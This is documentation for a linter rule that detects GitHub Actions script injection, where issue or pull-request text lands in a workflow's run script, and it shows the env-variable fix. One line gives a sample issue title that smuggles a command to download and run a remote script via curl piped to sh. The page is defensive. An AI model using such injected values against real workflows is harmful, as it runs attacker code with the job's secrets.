# workflow-script-injection

Severity: error.

## What it finds

Expressions such as `${{ github.event.issue.title }}` inside a `run` script or the script of `actions/github-script`, in workflows and composite actions, when anyone who opens an issue or a pull request can choose the value.

Workflows that only start by hand or on a schedule are left out, because no stranger writes anything for them. So is `github.head_ref` when no event is about a pull request, because it is [empty](https://docs.github.com/en/actions/reference/workflows-and-actions/contexts#github-context). So is `toJSON(...)` between `<< 'END'` and `END`, where the shell changes nothing.

It does not follow a value through step outputs or inputs. [workflow-indirect-injection](workflow-indirect-injection.md) follows it through `env`.

## Why it matters

GitHub puts the text in the script before running it. An issue called `"; curl example.com | sh; "` becomes a command, which runs with the token and the secrets of the job.

## How to fix it

Pass the value in a variable:

```yaml
- run: echo "$TITLE"
  env:
    TITLE: ${{ github.event.issue.title }}
```

In `actions/github-script`, use `context.payload` or `process.env`.

## When to turn it off

Do not. If one place is safe, ignore just that line and say why. [zizmor](https://github.com/zizmorcore/zizmor) looks for this in more places.
